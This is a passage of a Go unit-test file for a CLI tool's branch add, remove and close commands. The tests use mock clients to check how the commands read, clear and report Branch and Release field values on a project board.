			writes: []string{"ITEM_1 Status=Backlog", "ITEM_1 Release="}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			mock := reassignedMock()
			mock.subIssues = mock.subIssues[:1]
			mock.projectFields = []api.ProjectField{{Name: "Status"}, {Name: "Branch"}, {Name: "Release"}}
			mock.branchFieldValues = map[string]map[string]string{
				"Release": {"ITEM_1": tc.mapped},
				"Branch":  {"ITEM_1": tc.moved},
			}
			cfg := testBranchConfig()
			cfg.Fields["branch"] = config.Field{Field: "Release"}
			cmd, buf := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: own, yes: true}, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			if got := fieldWrites(mock); !slices.Equal(got, tc.writes) {
				t.Errorf("Expected writes %v, got %v", tc.writes, got)
			}
			left := tc.writes == nil
			if (len(mock.removeLabelCalls) == 0) != left {
				t.Errorf("Expected the label kept: %v, got removals %+v", left, mock.removeLabelCalls)
			}
			if strings.Contains(buf.String(), "#41 - Moved away (Branch: "+other+")") != left {
				t.Errorf("Expected the other-branch report: %v, got %q", left, buf.String())
			}
		})
	}
}

// An issue found by the mapped field alone can be reassigned the same way.
func TestRunBranchCloseWithDeps_LeavesUnlinkedIssueTheMoveFieldPutsOnAnotherBranch(t *testing.T) {
	mock := reassignedMock()
	mock.subIssues = nil
	mock.projectFields = []api.ProjectField{{Name: "Status"}, {Name: "Branch"}, {Name: "Release"}}
	mock.minimalProjectItems = []api.MinimalProjectItem{{
		IssueID: "ISSUE_1", IssueNumber: 41, IssueState: "OPEN", Repository: "testowner/testrepo",
		FieldValues: []api.FieldValue{{Field: "Release", Value: "release/v1.2.0"}},
	}}
	mock.branchFieldValues = map[string]map[string]string{
		"Release": {"ITEM_1": "release/v1.2.0"},
		"Branch":  {"ITEM_1": "patch/v1.1.1"},
	}
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Release"}
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, cfg, mock)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 {
		t.Errorf("Expected #41 unchanged, got setField=%+v removeLabel=%+v", mock.setFieldCalls, mock.removeLabelCalls)
	}
	if !strings.Contains(buf.String(), "(Branch: patch/v1.1.1)") {
		t.Errorf("Expected #41 reported, got %q", buf.String())
	}
}

// issueFieldMock has one sub-issue on a board whose Branch field shows an
// organization issue field: GetProjectItemFieldValue reads it as empty, and
// only the item query holds value.
func issueFieldMock(field api.ProjectField, value string) *mockBranchClient {
	mock := reassignedMock()
	mock.subIssues = mock.subIssues[:1]
	mock.subIssues[0].Repository = api.Repository{Owner: "testowner", Name: "testrepo"}
	mock.projectFields = []api.ProjectField{{Name: "Status"}, field}
	mock.branchFieldValues = map[string]map[string]string{"Branch": {}}
	item := api.ProjectItem{
		ID: "ITEM_1",
		Issue: &api.Issue{ID: "ISSUE_1", Number: 41,
			Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	if value != "" {
		item.FieldValues = []api.FieldValue{{Field: "Branch", Value: value}}
	}
	mock.projectItems = []api.ProjectItem{item}
	return mock
}

func TestRunBranchCloseWithDeps_ReadsBranchFromOrganizationIssueField(t *testing.T) {
	issueField := api.ProjectField{Name: "Branch", IssueField: &api.IssueFieldInfo{ID: "IF_1", DataType: "TEXT"}}
	// Fetched without classification, so it may be an issue field.
	unclassified := api.ProjectField{Name: "Branch", Unclassified: true}
	cached := api.ProjectField{Name: "Branch", FromCache: true}
	mapped := statusUnreadableConfig()
	for name, tc := range map[string]struct {
		field  api.ProjectField
		cfg    *config.Config
		value  string
		writes []string // empty when the issue is left unchanged
	}{
		"another branch, mapped":       {field: issueField, cfg: mapped, value: "patch/v1.1.1"},
		"another branch, unmapped":     {field: issueField, cfg: testBranchConfig(), value: "patch/v1.1.1"},
		"another branch, unclassified": {field: unclassified, cfg: mapped, value: "patch/v1.1.1"},
		"another branch, cached":       {field: cached, cfg: mapped, value: "patch/v1.1.1"},
		"the closing branch": {field: issueField, cfg: mapped, value: "release/v1.2.0",
			writes: []string{"ITEM_1 Status=Backlog", "ITEM_1 Branch="}},
		"empty": {field: issueField, cfg: mapped,
			writes: []string{"ITEM_1 Status=Backlog", "ITEM_1 Branch="}},
	} {
		t.Run(name, func(t *testing.T) {
			mock := issueFieldMock(tc.field, tc.value)
			cmd, _ := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, tc.cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			if got := fieldWrites(mock); !slices.Equal(got, tc.writes) {
				t.Errorf("Expected writes %v, got %v", tc.writes, got)
			}
			if (len(mock.removeLabelCalls) == 0) != (tc.writes == nil) {
				t.Errorf("Unexpected label removals: %+v", mock.removeLabelCalls)
			}
		})
	}
}

// An issue field value close cannot get may name another branch.
func TestRunBranchCloseWithDeps_UnreadableIssueFieldHoldsTheClose(t *testing.T) {
	for name, tc := range map[string]struct {
		breakIt func(*mockBranchClient)
		want    string
	}{
		"item query fails": {
			breakIt: func(m *mockBranchClient) { m.getProjectItemsByIssuesErr = errors.New("items refused") },
			want:    "items refused",
		},
		"item not returned": {
			breakIt: func(m *mockBranchClient) { m.projectItems = nil },
			want:    "could not read the status or Branch field of 1 issue(s)",
		},
	} {
		t.Run(name, func(t *testing.T) {
			mock := issueFieldMock(api.ProjectField{Name: "Branch", IssueField: &api.IssueFieldInfo{ID: "IF_1"}}, "patch/v1.1.1")
			tc.breakIt(mock)
			cmd, _ := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), mock)

			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("Expected an error containing %q, got: %v", tc.want, err)
			}
			if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 || len(mock.closeIssueCalls) != 0 {
				t.Errorf("Expected nothing written, got setField=%+v removeLabel=%+v close=%+v",
					mock.setFieldCalls, mock.removeLabelCalls, mock.closeIssueCalls)
			}
		})
	}
}

// removeIssueFieldMock is issueFieldMock set up for `branch remove 41`.
func removeIssueFieldMock(field api.ProjectField, value string) *mockBranchClient {
	mock := issueFieldMock(field, value)
	mock.issueByNumber = &api.Issue{ID: "ISSUE_1", Number: 41, State: "OPEN",
		Repository: api.Repository{Owner: "testowner", Name: "testrepo"}}
	return mock
}

// #1171: an issue on the active branch by an organization issue field is
// removed, not reported as unassigned.
func TestRunBranchRemoveWithDeps_ReadsBranchFromOrganizationIssueField(t *testing.T) {
	for name, field := range map[string]api.ProjectField{
		"issue field": {Name: "Branch", IssueField: &api.IssueFieldInfo{ID: "IF_1", DataType: "SINGLE_SELECT"}},
		// Fetched without classification, so it may be an issue field.
		"unclassified": {Name: "Branch", Unclassified: true},
		"cached":       {Name: "Branch", FromCache: true},
	} {
		t.Run(name, func(t *testing.T) {
			mock := removeIssueFieldMock(field, "release/v1.2.0")
			cmd, buf := newTestBranchCmd()

			err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, statusUnreadableConfig(), mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			if got, want := fieldWrites(mock), []string{"ITEM_1 Branch="}; !slices.Equal(got, want) {
				t.Errorf("Expected writes %v, got %v", want, got)
			}
			if len(mock.removeSubIssueCalls) != 1 || len(mock.removeLabelCalls) != 1 {
				t.Errorf("Expected the sub-issue unlinked and the label removed, got unlink=%+v removeLabel=%+v",
					mock.removeSubIssueCalls, mock.removeLabelCalls)
			}
			if want := "Removed #41 from release release/v1.2.0"; !strings.Contains(buf.String(), want) {
				t.Errorf("Expected %q, got %q", want, buf.String())
			}
		})
	}
}

// An issue field value remove cannot get may name the active branch or another.
func TestRunBranchRemoveWithDeps_UnreadableIssueFieldFails(t *testing.T) {
	for name, tc := range map[string]struct {
		breakIt func(*mockBranchClient)
		want    string
	}{
		"item query fails": {
			breakIt: func(m *mockBranchClient) { m.getProjectItemsByIssuesErr = errors.New("items refused") },
			want:    "items refused",
		},
		"item not returned": {
			breakIt: func(m *mockBranchClient) { m.projectItems = nil },
			want:    "the project item was not returned",
		},
	} {
		t.Run(name, func(t *testing.T) {
			mock := removeIssueFieldMock(api.ProjectField{Name: "Branch", IssueField: &api.IssueFieldInfo{ID: "IF_1"}}, "release/v1.2.0")
			tc.breakIt(mock)
			cmd, buf := newTestBranchCmd()

			err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, statusUnreadableConfig(), mock)

			if err == nil || !strings.Contains(err.Error(), "failed to get current branch field value") ||
				!strings.Contains(err.Error(), tc.want) {
				t.Fatalf("Expected a read error containing %q, got: %v (output %q)", tc.want, err, buf.String())
			}
			if len(mock.setFieldCalls) != 0 || len(mock.removeSubIssueCalls) != 0 || len(mock.removeLabelCalls) != 0 {
				t.Errorf("Expected nothing written, got setField=%+v unlink=%+v removeLabel=%+v",
					mock.setFieldCalls, mock.removeSubIssueCalls, mock.removeLabelCalls)
			}
		})
	}
}

// Another branch named by an organization issue field is refused, and an empty
// one is still reported as unassigned.
func TestRunBranchRemoveWithDeps_LeavesOrganizationIssueFieldNotOnTheActiveBranch(t *testing.T) {
	issueField := api.ProjectField{Name: "Branch", IssueField: &api.IssueFieldInfo{ID: "IF_1", DataType: "SINGLE_SELECT"}}
	for name, tc := range map[string]struct {
		value   string
		wantOut string
		wantErr string
	}{
		"another branch": {value: "patch/v1.1.1",
			wantErr: "issue #41 is assigned to branch patch/v1.1.1, not to the active branch release/v1.2.0"},
		"empty": {wantOut: "Issue #41 is not assigned to a release\n"},
	} {
		t.Run(name, func(t *testing.T) {
			mock := removeIssueFieldMock(issueField, tc.value)
			cmd, buf := newTestBranchCmd()

			err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, statusUnreadableConfig(), mock)

			gotErr := ""
			if err != nil {
				gotErr = err.Error()
			}
			if gotErr != tc.wantErr || buf.String() != tc.wantOut {
				t.Errorf("Expected error %q and output %q, got %q and %q", tc.wantErr, tc.wantOut, gotErr, buf.String())
			}
			if len(mock.setFieldCalls) != 0 || len(mock.removeSubIssueCalls) != 0 || len(mock.removeLabelCalls) != 0 {
				t.Errorf("Expected nothing written, got setField=%+v unlink=%+v removeLabel=%+v",
					mock.setFieldCalls, mock.removeSubIssueCalls, mock.removeLabelCalls)
			}
		})
	}
}

// #1163, for remove: the config maps "Release" while `move --branch` writes the
// board's "Branch" field, so either one can hold the issue's branch.
func TestRunBranchRemoveWithDeps_ChecksTheMappedFieldAndTheFieldMoveWrites(t *testing.T) {
	const own, other = "release/v1.2.0", "patch/v1.1.1"
	for _, tc := range []struct {
		name          string
		mapped, moved string   // values of "Release" and "Branch"
		writes        []string // empty when the issue is left unchanged
		wantErr       bool
	}{
		{name: "move field names another branch", mapped: own, moved: other, wantErr: true},
		{name: "mapped empty, move field names another branch", moved: other, wantErr: true},
		{name: "both name the active branch", mapped: own, moved: own,
			writes: []string{"ITEM_1 Release=", "ITEM_1 Branch="}},
		{name: "only the move field names the active branch", moved: own,
			writes: []string{"ITEM_1 Release=", "ITEM_1 Branch="}},
		{name: "both empty"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			mock := removeIssueFieldMock(api.ProjectField{Name: "Branch"}, "")
			mock.projectFields = append(mock.projectFields, api.ProjectField{Name: "Release"})
			mock.branchFieldValues = map[string]map[string]string{
				"Release": {"ITEM_1": tc.mapped},
				"Branch":  {"ITEM_1": tc.moved},
			}
			cfg := testBranchConfig()
			cfg.Fields["branch"] = config.Field{Field: "Release"}
			cmd, _ := newTestBranchCmd()

			err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, cfg, mock)

			if (err != nil) != tc.wantErr {
				t.Fatalf("Expected a refusal: %v, got: %v", tc.wantErr, err)
			}
			if got := fieldWrites(mock); !slices.Equal(got, tc.writes) {
				t.Errorf("Expected writes %v, got %v", tc.writes, got)
			}
			if (len(mock.removeSubIssueCalls) == 0) != (tc.writes == nil) {
				t.Errorf("Unexpected unlinks: %+v", mock.removeSubIssueCalls)
			}
		})
	}
}

// Field reads and writes match names exactly, so the mapped field is resolved as
// `move --branch` resolves it: spelled as the board spells it, and the default
// mapping standing for Release on a board that has no Branch.
func TestRunBranchRemoveWithDeps_ResolvesTheMappedFieldAgainstTheBoard(t *testing.T) {
	for name, tc := range map[string]struct{ mapped, board string }{
		"mapping differs in case":         {mapped: "branch", board: "Branch"},
		"default mapping on legacy board": {mapped: "Branch", board: "Release"},
	} {
		t.Run(name, func(t *testing.T) {
			mock := removeIssueFieldMock(api.ProjectField{Name: tc.board}, "")
			mock.branchFieldValues = map[string]map[string]string{
				tc.mapped: {},
				tc.board:  {"ITEM_1": "release/v1.2.0"},
			}
			mock.setFieldErrs = map[string]error{tc.mapped: errors.New("field not found in project")}
			cfg := testBranchConfig()
			cfg.Fields["branch"] = config.Field{Field: tc.mapped}
			cmd, _ := newTestBranchCmd()

			err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			if got, want := fieldWrites(mock), []string{"ITEM_1 " + tc.board + "="}; !slices.Equal(got, want) {
				t.Errorf("Expected writes %v, got %v", want, got)
			}
		})
	}
}

// branchFieldCases are the mapping and board pairs on which the mapping as
// written is not the field `move --branch` writes (#1170).
var branchFieldCases = map[string]struct{ mapped, board string }{
	"mapping differs in case":         {mapped: "branch", board: "Branch"},
	"default mapping on legacy board": {mapped: "Branch", board: "Release"},
	"no mapping":                      {board: "Branch"},
	"no mapping on legacy board":      {board: "Release"},
}

// branchFieldCaseMock is removeIssueFieldMock on a board whose branch field is
// board, holding value: writing any other branch field name fails.
func branchFieldCaseMock(board, value string) (*mockBranchClient, *config.Config) {
	mock := removeIssueFieldMock(api.ProjectField{Name: board}, "")
	mock.branchFieldValues = map[string]map[string]string{board: {"ITEM_1": value}}
	mock.setFieldErrs = map[string]error{}
	for _, name := range []string{"branch", "Branch", "Release"} {
		if name != board {
			mock.setFieldErrs[name] = errors.New("field not found in project")
		}
	}
	return mock, testBranchConfig()
}

func TestRunBranchAddWithDeps_WritesTheFieldMoveWrites(t *testing.T) {
	for name, tc := range branchFieldCases {
		t.Run(name, func(t *testing.T) {
			mock, cfg := branchFieldCaseMock(tc.board, "")
			if tc.mapped != "" {
				cfg.Fields["branch"] = config.Field{Field: tc.mapped}
			}
			cmd, _ := newTestBranchCmd()

			err := runBranchAddWithDeps(cmd, &branchAddOptions{issueNumber: 41}, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			if got, want := fieldWrites(mock), []string{"ITEM_1 " + tc.board + "=release/v1.2.0"}; !slices.Equal(got, want) {
				t.Errorf("Expected writes %v, got %v", want, got)
			}
		})
	}
}

// Without the board's fields add cannot tell which one to write.
func TestRunBranchAddWithDeps_FieldLookupFailureWritesNothing(t *testing.T) {
	mock, cfg := branchFieldCaseMock("Branch", "")
	mock.getProjectFieldsErr = errors.New("fields refused")
	cmd, _ := newTestBranchCmd()

	err := runBranchAddWithDeps(cmd, &branchAddOptions{issueNumber: 41}, cfg, mock)

	if err == nil || !strings.Contains(err.Error(), "failed to get project fields: fields refused") {
		t.Fatalf("Expected the field lookup error, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 || len(mock.addSubIssueCalls) != 0 {
		t.Errorf("Expected nothing written, got setField=%+v link=%+v", mock.setFieldCalls, mock.addSubIssueCalls)
	}
}

func TestRunBranchRemoveWithDeps_ClearsTheFieldMoveWrites(t *testing.T) {
	for name, tc := range branchFieldCases {
		t.Run(name, func(t *testing.T) {
			mock, cfg := branchFieldCaseMock(tc.board, "release/v1.2.0")
			if tc.mapped != "" {
				cfg.Fields["branch"] = config.Field{Field: tc.mapped}
			}
			cmd, _ := newTestBranchCmd()

			err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			if got, want := fieldWrites(mock), []string{"ITEM_1 " + tc.board + "="}; !slices.Equal(got, want) {
				t.Errorf("Expected writes %v, got %v", want, got)
			}
		})
	}
}

// close reads the fields through the same helper as remove.
func TestRunBranchCloseWithDeps_ClearsReleaseForTheDefaultMappingOnALegacyBoard(t *testing.T) {
	mock := reassignedMock()
	mock.subIssues = mock.subIssues[:1]
	mock.projectFields = []api.ProjectField{{Name: "Status"}, {Name: "Release"}}
	mock.branchFieldValues = map[string]map[string]string{"Release": {"ITEM_1": "release/v1.2.0"}}
	mock.setFieldErrs = map[string]error{"Branch": errors.New("field not found in project")}
	cmd, _ := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), mock)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if got, want := fieldWrites(mock), []string{"ITEM_1 Status=Backlog", "ITEM_1 Release="}; !slices.Equal(got, want) {
		t.Errorf("Expected writes %v, got %v", want, got)
	}
}

// unlinkedIssueMock has no sub-issues, and one open issue on a board with
// fields: only the search by field value can find #41, whose fields hold values.
func unlinkedIssueMock(values map[string]string, fields ...string) *mockBranchClient {
	mock := reassignedMock()
	mock.subIssues = nil
	mock.projectFields = []api.ProjectField{{Name: "Status"}}
	mock.branchFieldValues = map[string]map[string]string{}
	item := api.MinimalProjectItem{
		IssueID: "ISSUE_1", IssueNumber: 41, IssueState: "OPEN", Repository: "testowner/testrepo",
	}
	for _, name := range fields {
		mock.projectFields = append(mock.projectFields, api.ProjectField{Name: name})
		mock.branchFieldValues[name] = map[string]string{"ITEM_1": values[name]}
		if values[name] != "" {
			item.FieldValues = append(item.FieldValues, api.FieldValue{Field: name, Value: values[name]})
		}
	}
	mock.minimalProjectItems = []api.MinimalProjectItem{item}
	return mock
}

// #1170: close searches the field resolved against the board, not the raw
// mapping, so an issue with no sub-issue link is found on every board move writes.
func TestRunBranchCloseWithDeps_FindsUnlinkedIssueByTheResolvedBranchField(t *testing.T) {
	const own = "release/v1.2.0"
	for name, tc := range map[string]struct{ mapped, board string }{
		"default mapping on legacy board": {mapped: "Branch", board: "Release"},
		"mapping differs in case":         {mapped: "branch", board: "Branch"},
		"no mapping":                      {board: "Branch"},
		"no mapping on legacy board":      {board: "Release"},
		"board spells it in lower case":   {mapped: "Branch", board: "branch"},
	} {
		t.Run(name, func(t *testing.T) {
			mock := unlinkedIssueMock(map[string]string{tc.board: own}, tc.board)
			cfg := statusUnreadableConfig()
			delete(cfg.Fields, "branch")
			if tc.mapped != "" {
				cfg.Fields["branch"] = config.Field{Field: tc.mapped}
			}
			cmd, _ := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: own, yes: true}, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			want := []string{"ITEM_1 Status=Backlog", "ITEM_1 " + tc.board + "="}
			if got := fieldWrites(mock); !slices.Equal(got, want) {
				t.Errorf("Expected writes %v, got %v", want, got)
			}
		})
	}
}

// #1170: move, list and view use only the mapped field, so a value left in
// another field does not put an unlinked issue on the closing branch.
func TestRunBranchCloseWithDeps_IgnoresALeftoverBranchValueOnAnUnlinkedIssue(t *testing.T) {
	const own, other = "release/v1.2.0", "patch/v1.1.1"
	for name, tc := range map[string]struct {
		mapped string
		board  []string
		values map[string]string
	}{
		"mapped field empty": {mapped: "Target Line", board: []string{"Target Line", "Branch"},
			values: map[string]string{"Branch": own}},
		"mapped field names another branch": {mapped: "Target Line", board: []string{"Target Line", "Branch"},
			values: map[string]string{"Target Line": other, "Branch": own}},
		"mapped Release beside Branch": {mapped: "Release", board: []string{"Release", "Branch"},
			values: map[string]string{"Branch": own}},
		"mapped field missing": {mapped: "Target Line", board: []string{"Branch"},
			values: map[string]string{"Branch": own}},
	} {
		t.Run(name, func(t *testing.T) {
			mock := unlinkedIssueMock(tc.values, tc.board...)
			cfg := statusUnreadableConfig()
			cfg.Fields["branch"] = config.Field{Field: tc.mapped}
			cmd, _ := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: own, yes: true}, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 {
				t.Errorf("Expected #41 unchanged, got setField=%+v removeLabel=%+v", mock.setFieldCalls, mock.removeLabelCalls)
			}
		})
	}
}

// #1170: under the default mapping or none, an issue's branch is its Branch
// value, else its Release value, as list and view read it. close, with or without
// a sub-issue link, and remove act on the issue exactly when list shows it there.
func TestBranchCloseAndRemove_AgreeWithListOnTheFieldThatPutsAnIssueOnABranch(t *testing.T) {
	const own, other = "release/v1.2.0", "patch/v1.1.1"
	values := []struct {
		name            string
		branch, release string
		on              bool // list shows the issue on own
	}{
		{name: "Release alone", release: own, on: true},
		{name: "Branch over a leftover Release", branch: own, release: other, on: true},
		{name: "both", branch: own, release: own, on: true},
		{name: "Branch names another", branch: other, release: own},
		{name: "Release names another", release: other},
	}
	for _, mapped := range []string{"", "Branch"} {
		for _, v := range values {
			board := map[string]string{"Branch": v.branch, "Release": v.release}
			cfg := statusUnreadableConfig()
			delete(cfg.Fields, "branch")
			if mapped != "" {
				cfg.Fields["branch"] = config.Field{Field: mapped}
			}
			linked := func() *mockBranchClient {
				mock := removeIssueFieldMock(api.ProjectField{Name: "Branch"}, "")
				mock.projectFields = append(mock.projectFields, api.ProjectField{Name: "Release"})
				mock.branchFieldValues = map[string]map[string]string{
					"Branch": {"ITEM_1": v.branch}, "Release": {"ITEM_1": v.release},
				}
				return mock
			}
			closeOpts := &branchCloseOptions{branchName: own, yes: true}
			runs := map[string]struct {
				mock *mockBranchClient
				run  func(*cobra.Command, branchClient) error
			}{
				"close linked": {linked(), func(cmd *cobra.Command, c branchClient) error {
					return runBranchCloseWithDeps(cmd, closeOpts, cfg, c)
				}},
				"close unlinked": {unlinkedIssueMock(board, "Branch", "Release"), func(cmd *cobra.Command, c branchClient) error {
					return runBranchCloseWithDeps(cmd, closeOpts, cfg, c)
				}},
				"remove": {linked(), func(cmd *cobra.Command, c branchClient) error {
					err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, cfg, c)
					if err != nil && strings.Contains(err.Error(), "is assigned to branch") {
						return nil // refused: nothing written
					}
					return err
				}},
			}
			for command, tc := range runs {
				t.Run(fmt.Sprintf("%s/mapping %q/%s", command, mapped, v.name), func(t *testing.T) {
					cmd, _ := newTestBranchCmd()

					err := tc.run(cmd, tc.mock)

					if err != nil {
						t.Fatalf("Expected no error, got: %v", err)
					}
					var cleared []string
					for _, c := range tc.mock.setFieldCalls {
						if c.value == "" && board[c.fieldID] != "" {
							cleared = append(cleared, c.fieldID)
						}
					}
					var want []string // every value goes, so no leftover resurfaces
					for _, name := range []string{"Branch", "Release"} {
						if v.on && board[name] != "" {
							want = append(want, name)
						}
					}
					if !slices.Equal(cleared, want) || (!v.on && len(tc.mock.setFieldCalls) != 0) {
						t.Errorf("Expected cleared %v, got %v (writes %v)", want, cleared, fieldWrites(tc.mock))
					}
				})
			}
		}
	}
}

// #1170: a mapped field the project lacks holds nothing to clear, and trying to
// clear it would stop the other fields from being cleared.
func TestRunBranchCloseWithDeps_DoesNotClearAFieldTheProjectLacks(t *testing.T) {
	mock := reassignedMock()
	mock.subIssues = mock.subIssues[:1]
	mock.projectFields = []api.ProjectField{{Name: "Status"}, {Name: "Branch"}}
	mock.branchFieldValues = map[string]map[string]string{"Branch": {"ITEM_1": "release/v1.2.0"}, "Target Line": {}}
	mock.setFieldErrs = map[string]error{"Target Line": errors.New("field not found in project")}
	cfg := statusUnreadableConfig()
	cfg.Fields["branch"] = config.Field{Field: "Target Line"}
	cmd, _ := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, cfg, mock)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if got, want := fieldWrites(mock), []string{"ITEM_1 Status=Backlog", "ITEM_1 Branch="}; !slices.Equal(got, want) {
		t.Errorf("Expected writes %v, got %v", want, got)
	}
}

// #1170: move and create refuse a custom mapped field the project lacks, so
// close and remove, which leave it out, say so.
func TestRunBranchCloseAndRemove_WarnAboutAMappedFieldTheProjectLacks(t *testing.T) {
	for name, run := range map[string]func(*cobra.Command, *config.Config, branchClient) error{
		"close": func(cmd *cobra.Command, cfg *config.Config, client branchClient) error {
			return runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, cfg, client)
		},
		"remove": func(cmd *cobra.Command, cfg *config.Config, client branchClient) error {
			return runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, cfg, client)
		},
	} {
		t.Run(name, func(t *testing.T) {
			mock := removeIssueFieldMock(api.ProjectField{Name: "Branch"}, "")
			cfg := statusUnreadableConfig()
			cfg.Fields["branch"] = config.Field{Field: "Target Line"}
			cmd, buf := newTestBranchCmd()

			err := run(cmd, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			want := `Warning: no field named "Target Line" in the project; it was not read or cleared`
			if !strings.Contains(buf.String(), want) {
				t.Errorf("Expected %q, got %q", want, buf.String())
			}
		})
	}
}

// A second field that cannot be cleared leaves the first one cleared, which the
// error has to say. The sub-issue link stays for the next run.
func TestRunBranchRemoveWithDeps_ReportsPartlyClearedBranchFields(t *testing.T) {
	mock := removeIssueFieldMock(api.ProjectField{Name: "Branch"}, "")
	mock.projectFields = append(mock.projectFields, api.ProjectField{Name: "Release"})
	mock.branchFieldValues = map[string]map[string]string{
		"Release": {"ITEM_1": "release/v1.2.0"},
		"Branch":  {"ITEM_1": "release/v1.2.0"},
	}
	mock.setFieldErrs = map[string]error{"Branch": errors.New("write refused")}
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Release"}
	cmd, buf := newTestBranchCmd()

	err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 41}, cfg, mock)

	want := "partial success: cleared the Release field of #41, but clear the Branch field failed: write refused"
	if !api.IsPartialSuccess(err) || err.Error() != want {
		t.Errorf("Expected a partial success %q, got: %v", want, err)
	}
	if len(mock.removeSubIssueCalls) != 0 || len(mock.removeLabelCalls) != 0 || buf.Len() != 0 {
		t.Errorf("Expected nothing further, got unlink=%+v removeLabel=%+v output=%q",
			mock.removeSubIssueCalls, mock.removeLabelCalls, buf.String())
	}
}

// An issue whose Branch value cannot be read may be on another branch, so the
// close changes nothing, as for an unreadable status.
func TestRunBranchCloseWithDeps_UnreadableBranchFieldHoldsTheClose(t *testing.T) {
	mock := reassignedMock()
	mock.getFieldErrs = map[string]error{"Branch": errors.New("branch read refused")}
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), mock)

	if err == nil || !strings.Contains(err.Error(), "could not read the status or Branch field of 2 issue(s): branch read refused") {
		t.Fatalf("Expected the close held on the Branch read, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 || len(mock.closeIssueCalls) != 0 {
		t.Errorf("Expected nothing written, got setField=%+v removeLabel=%+v close=%+v",
			mock.setFieldCalls, mock.removeLabelCalls, mock.closeIssueCalls)
	}
	if !strings.Contains(buf.String(), "could not read the Branch field for #41") {
		t.Errorf("Expected a warning naming #41, got %q", buf.String())
	}
}

// An empty branch name must not match every issue with an unset field.
func TestFindIssuesByBranchField_EmptyBranchMatchesNothing(t *testing.T) {
	mock := &mockBranchClient{minimalProjectItems: []api.MinimalProjectItem{
		{IssueID: "ISSUE_1", IssueNumber: 41, Repository: "testowner/testrepo"},
	}}

	found, _, err := findIssuesByBranchField(mock, "PROJECT_1", []string{"Branch"}, "testowner", "testrepo", "", nil)

	if err != nil || len(found) != 0 {
		t.Errorf("Expected no issues and no error, got %+v, %v", found, err)
	}
}

// ============================================================================
// Release Close Default to Current Tests (Issue #479)
// ============================================================================

func TestFindAllActiveBranches(t *testing.T) {
	tests := []struct {
		name     string
		issues   []api.Issue
		expected int
	}{
		{
			name:     "no issues",
			issues:   []api.Issue{},
			expected: 0,
		},
		{
			name: "no release issues",
			issues: []api.Issue{
				{Title: "Bug: something broken"},
				{Title: "Feature: new thing"},
			},
			expected: 0,
		},
		{
			name: "one release",
			issues: []api.Issue{
				{Title: "Branch: v1.0.0"},
			},
			expected: 1,
		},
		{
			name: "multiple releases",
			issues: []api.Issue{
				{Title: "Branch: v1.0.0"},
				{Title: "Branch: patch/v1.0.1"},
				{Title: "Bug: something"},
			},
			expected: 2,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := findAllActiveBranches(tt.issues)
			if len(result) != tt.expected {
				t.Errorf("findAllActiveBranches() returned %d releases, want %d", len(result), tt.expected)
			}
		})
	}
}

// =============================================================================
// #862: branch add/close membership symmetry + multi-active-branch disambiguation
// =============================================================================

// AC1: branch add links the issue as a sub-issue of the tracker so branch close
// (which enumerates via GetSubIssues) sees it.
func TestRunBranchAddWithDeps_LinksSubIssue(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
